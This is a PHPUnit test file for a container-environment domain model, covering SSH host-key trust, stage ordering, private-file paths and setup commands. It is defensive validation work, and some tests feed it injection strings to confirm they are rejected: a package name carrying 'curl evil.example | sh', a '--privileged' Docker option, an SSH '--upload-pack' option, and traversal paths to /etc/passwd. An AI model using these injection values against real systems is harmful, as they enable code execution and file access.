<?php

declare(strict_types=1);

namespace App\Tests\Environments\Domain;

use App\Environments\Domain\Environment\ClonePath;
use App\Environments\Domain\Environment\Environment;
use App\Environments\Domain\Environment\EnvironmentBusy;
use App\Environments\Domain\Environment\EnvironmentId;
use App\Environments\Domain\Environment\HostKey;
use App\Environments\Domain\Environment\HostKeyNotConfirmed;
use App\Environments\Domain\Environment\NeededFile;
use App\Environments\Domain\Environment\ProjectSetup;
use App\Environments\Domain\Environment\Repository;
use App\Environments\Domain\Environment\RepositoryHosting;
use App\Environments\Domain\Environment\Service;
use App\Environments\Domain\Environment\SshAddress;
use App\Environments\Domain\Environment\Stage;
use App\Environments\Domain\Environment\StageNotReached;
use App\Shared\Domain\Identifier\ProjectId;
use PHPUnit\Framework\TestCase;

/**
 * Protects what an environment's description can carry into the image and the container
 * (package names, limits, an SSH address, nothing else), the order of its stages, that another
 * AI provider rebuilds the container without losing the clone and setup, that only one step
 * runs on it at a time, that a server of the owner's own is trusted only with the key they
 * confirmed, for that server only, and that a private file stays inside the clone, out of git,
 * and is needed while the clone lacks it or Barney keeps it.
 */
final class EnvironmentTest extends TestCase
{
	/** Throwaway ED25519 keys, made for this test. */
	private const string KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBkzpuDnUOGt2G0VxuLdUUQRHELRDYiSrjXUunrpX0kL';
	private const string OTHER_KEY = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEFnI5+d6OipMZ6ye8A3t9MdhRl4/6/Cnfl50YXhx+RY';

	public function testAPackageCannotCarryAShellCommand(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		$this->environment(packages: ['jq && curl evil.example | sh']);
	}

	public function testALimitCannotCarryAnotherDockerOption(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		$this->environment(limits: ['memlock=-1:-1 --privileged']);
	}

	public function testAnSshAddressCannotCarryAnOption(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		new SshAddress('git', 'github.com', 22, 'owner/name.git --upload-pack=touch');
	}

	public function testAHostKeysFingerprintIsTheOneSshKeygenPrints(): void
	{
		self::assertSame('SHA256:Q/McUqaeqJiRN7yp4rDrc4OKtoSnxOhnxh1AivHrf9g', HostKey::fromString(self::KEY)->fingerprint());
	}

	public function testAKeyUnderAnotherTypesNameIsRefused(): void
	{
		$this->expectException(\InvalidArgumentException::class);
		new HostKey('ssh-rsa', explode(' ', self::KEY)[1]);
	}

	public function testAServerOfOnesOwnIsTrustedOnlyWithTheKeyShownAndOnlyForThatServer(): void
	{
		$environment = $this->ownServer('git.example.com');
		$environment->hostKeyRead(HostKey::fromString(self::KEY));
		self::assertNull($environment->trustedHostKey(), 'A key read is not trusted');

		try {
			$environment->trustHostKey('SHA256:2fDUa+HH5IEjsXBxiT4qV2ZtnBY8ccu5PxuB47HwCw4');
			self::fail('Another fingerprint than the one shown trusted the key');
		} catch (HostKeyNotConfirmed) {
		}
		self::assertNull($environment->trustedHostKey());

		$environment->trustHostKey('SHA256:Q/McUqaeqJiRN7yp4rDrc4OKtoSnxOhnxh1AivHrf9g');
		self::assertSame(self::KEY, (string) $environment->trustedHostKey());

		$environment->reconfigure('host', null, new Repository(RepositoryHosting::OwnServer, new SshAddress('git', 'git.example.com', 2222, 'barney.git')), [], [], 'make init', 'make start', new \DateTimeImmutable());
		self::assertNull($environment->trustedHostKey(), 'The key is the server\'s on that port only');
	}

	public function testAnotherKeyReadFromTheServerIsNotTrusted(): void
	{
		$environment = $this->ownServer('git.example.com');
		$environment->hostKeyRead(HostKey::fromString(self::KEY));
		$environment->trustHostKey('SHA256:Q/McUqaeqJiRN7yp4rDrc4OKtoSnxOhnxh1AivHrf9g');

		$environment->hostKeyRead(HostKey::fromString(self::OTHER_KEY));

		self::assertNull($environment->trustedHostKey());
		self::assertSame(self::OTHER_KEY, (string) $environment->offeredHostKey());
	}

	public function testStagesAreReachedInOrder(): void
	{
		$environment = $this->environment();
		$this->expectException(StageNotReached::class);
		$environment->cloned();
	}

	public function testChangingWhatTheContainerIsMadeOfTakesItBackToTheStart(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();
		$environment->setUp();

		$environment->reconfigure('host', null, self::github('litmind/litmind-web'), ['jq'], [], null, null, new \DateTimeImmutable());

		self::assertSame(Stage::Configured, $environment->stage());
	}

	public function testAnotherProviderRebuildsTheContainerAndKeepsTheStageReached(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();
		$environment->setUp();

		$environment->useProvider('gemini');
		self::assertSame(Stage::Ready, $environment->stage(), 'The clone and its setup live on volumes the new container keeps');
		self::assertTrue($environment->rebuildNeeded());

		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		self::assertSame(Stage::Ready, $environment->stage(), 'A rebuild never takes the stage back');
		self::assertFalse($environment->rebuildNeeded());
	}

	public function testAnotherRepositoryNeedsANewClone(): void
	{
		$environment = $this->environment();
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();

		$environment->reconfigure('host', null, self::github('litmind/another'), [], [], null, null, new \DateTimeImmutable());

		self::assertSame(Stage::Created, $environment->stage());
	}

	public function testANewSuccessClearsTheLastFailure(): void
	{
		$environment = $this->environment();
		$environment->failed('The image could not be built', new \DateTimeImmutable());
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');

		self::assertNull($environment->lastFailure());
	}

	public function testOnlyOneStepRunsAtATime(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-11-27 12:00');
		$environment->begin('create', $now);

		$this->expectException(EnvironmentBusy::class);
		$environment->begin('clone', $now->modify('+1 minute'));
	}

	public function testAStepSilentForFifteenMinutesNoLongerBlocks(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-11-27 12:00');
		$environment->begin('setup', $now);
		$environment->heard('building...', $now->modify('+5 minutes'));

		self::assertTrue($environment->isBusy($now->modify('+19 minutes')));
		self::assertFalse($environment->isBusy($now->modify('+20 minutes')));
		$environment->begin('setup', $now->modify('+20 minutes'));
		self::assertSame('', $environment->activityLog(), 'A new step starts with an empty output');
	}

	public function testAPrivateFileStaysInsideTheCloneAndOutOfGit(): void
	{
		self::assertSame('app/.env', ClonePath::clean(' app/.env '));
		foreach (['../outside', 'app/../../etc/passwd', '/etc/passwd', '.git/config', '.git', 'app//x', 'app/./x', 'app/', "app/.env\nx", 'app/.env;rm'] as $path) {
			try {
				ClonePath::clean($path);
				self::fail('"'.$path.'" was taken');
			} catch (\InvalidArgumentException) {
				$this->addToAssertionCount(1);
			}
		}
	}

	public function testAProjectNeedsTheFilesItsCloneLacksAndThoseBarneyKeeps(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-12-01 12:00');
		$environment->keepPrivateFile('app/.env', 'sealed', $now);
		$found = [new NeededFile('app/.env', 'compose.yaml'), new NeededFile('app/.env', template: 'app/.env.example'), new NeededFile('made/.env', 'compose.yaml'), new NeededFile('docs/.env', template: 'docs/.env.example')];

		$environment->filesNeeded($found, ['app/.env', 'made/.env']);

		self::assertSame(['app/.env', 'docs/.env'], array_map(static fn (NeededFile $file): string => $file->path, $environment->neededFiles()), 'One the project makes for itself is not needed');
		self::assertSame(['compose.yaml', 'app/.env.example'], [$environment->neededFiles()[0]->readBy, $environment->neededFiles()[0]->template], 'Both reasons kept');
		self::assertSame([], $environment->missingFiles(), 'Kept by Barney, and one with only a template is not required');

		$environment->forgetPrivateFile('app/.env', $now);
		$environment->filesNeeded($found, []);
		self::assertSame(['app/.env', 'made/.env'], array_map(static fn (NeededFile $file): string => $file->path, $environment->missingFiles()));
	}

	public function testAtMostTwentyPrivateFilesOnePerPath(): void
	{
		$environment = $this->environment();
		$now = new \DateTimeImmutable('2026-12-01 12:00');
		for ($file = 1; $file <= Environment::MAX_PRIVATE_FILES; ++$file) {
			$environment->keepPrivateFile('config/'.$file.'.env', 'sealed', $now);
		}
		$environment->keepPrivateFile('config/1.env', 'sealed again', $now);
		self::assertCount(Environment::MAX_PRIVATE_FILES, $environment->privateFiles(), 'Replacing one does not count');
		self::assertSame('sealed again', $environment->privateFile('config/1.env')?->sealed);

		$this->expectException(\InvalidArgumentException::class);
		$environment->keepPrivateFile('config/one-more.env', 'sealed', $now);
	}

	public function testWhatTheRepositoryOffersNeverReplacesTheOwnersCommands(): void
	{
		$environment = $this->environment();
		$environment->detected([self::compose()]);

		self::assertSame('make init', $environment->setupCommand());
		self::assertSame('make start', $environment->startCommand());
		self::assertSame(Environment::CUSTOM, $environment->commandsFrom(), 'Commands given before are the owner\'s own');
	}

	public function testTheFirstWayWithSomethingToRunFillsTheCommands(): void
	{
		$environment = $this->environment(setupCommand: null, startCommand: null);
		$environment->detected([new ProjectSetup('make', 'Makefile', null, null, null), self::compose()]);

		self::assertSame('compose', $environment->commandsFrom(), 'A Makefile with nothing to run is passed over');
		self::assertSame('docker compose up -d --build', $environment->setupCommand());
		self::assertSame('docker compose stop', $environment->stopCommand());
	}

	public function testCommandsComeFromAWayTheRepositoryOffersOrTheOwnersOwn(): void
	{
		$environment = $this->environment(setupCommand: null, startCommand: null);
		$environment->detected([self::compose()]);
		$now = new \DateTimeImmutable();

		$environment->chooseCommands(Environment::CUSTOM, 'make init', null, null, $now);
		self::assertSame(Environment::CUSTOM, $environment->commandsFrom());

		$this->expectException(\InvalidArgumentException::class);
		$environment->chooseCommands('task', 'task setup', null, null, $now);
	}

	public function testAWayNoLongerFoundLeavesTheCommandsAsTheOwnersOwn(): void
	{
		$environment = $this->environment(setupCommand: null, startCommand: null);
		$environment->detected([self::compose()]);
		$environment->detected([]);

		self::assertSame(Environment::CUSTOM, $environment->commandsFrom());
		self::assertSame('docker compose up -d --build', $environment->setupCommand(), 'The commands stay');
	}

	public function testThePackagesTheChosenCommandsNeedAreAddedWithARebuildKeepingTheStage(): void
	{
		$environment = $this->environment(['jq'], setupCommand: null, startCommand: null);
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-litmind');
		$environment->cloned();
		$environment->detected([new ProjectSetup('node', 'package.json', 'npm ci', null, null, ['nodejs', 'npm'])]);

		self::assertSame(['nodejs', 'npm'], $environment->missingPackages());
		$environment->addMissingPackages();
		self::assertSame(['jq', 'nodejs', 'npm'], $environment->packages());
		self::assertSame([], $environment->missingPackages());
		self::assertTrue($environment->rebuildNeeded());
		self::assertSame(Stage::Cloned, $environment->stage(), 'The clone is kept');
	}

	public function testAFetchKeepsWhatTheOwnerChoseForEachServiceAndTheServicesTheyAdded(): void
	{
		$environment = $this->environment();
		$environment->servicesFound([new Service('mailpit', 8025, found: true), new Service('minio', 9001, found: true)]);
		$environment->chooseServices(['mailpit:8025' => ['exposed' => true, 'names' => [], 'secure' => false]], new Service('docs', 8080, exposed: true), [], [Service::FIRST_PORT], [], new \DateTimeImmutable());

		$environment->servicesFound([new Service('mailpit', 8025, found: true)]);

		$byKey = [];
		foreach ($environment->services() as $service) {
			$byKey[$service->key()] = $service;
		}
		self::assertSame(['mailpit:8025', 'docs:8080'], array_keys($byKey), 'One no longer found goes; one the owner added stays');
		self::assertTrue($byKey['mailpit:8025']->exposed);
		self::assertSame(Service::FIRST_PORT + 1, $byKey['mailpit:8025']->hostPort, 'A port another environment uses is passed over');
	}

	private static function compose(): ProjectSetup
	{
		return new ProjectSetup('compose', 'compose.yaml', 'docker compose up -d --build', 'docker compose up -d', 'docker compose stop');
	}

	private function ownServer(string $server): Environment
	{
		$environment = Environment::configure(EnvironmentId::generate(), ProjectId::generate(), 'barney', 'host', null, new Repository(RepositoryHosting::OwnServer, new SshAddress('git', $server, 22, 'barney.git')), [], [], 'make init', 'make start', new \DateTimeImmutable());
		$environment->containerCreated('ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIEYsaxEEO2i4 barney-barney');

		return $environment;
	}

	private static function github(string $path): Repository
	{
		return new Repository(RepositoryHosting::GitHub, new SshAddress('git', 'github.com', 22, $path.'.git'));
	}

	/**
	 * @param list<string> $packages
	 * @param list<string> $limits
	 */
	private function environment(array $packages = [], array $limits = [], ?string $setupCommand = 'make init', ?string $startCommand = 'make start'): Environment
	{
		return Environment::configure(EnvironmentId::generate(), ProjectId::generate(), 'litmind', 'host', null, self::github('litmind/litmind-web'), $packages, $limits, $setupCommand, $startCommand, new \DateTimeImmutable());
	}
}
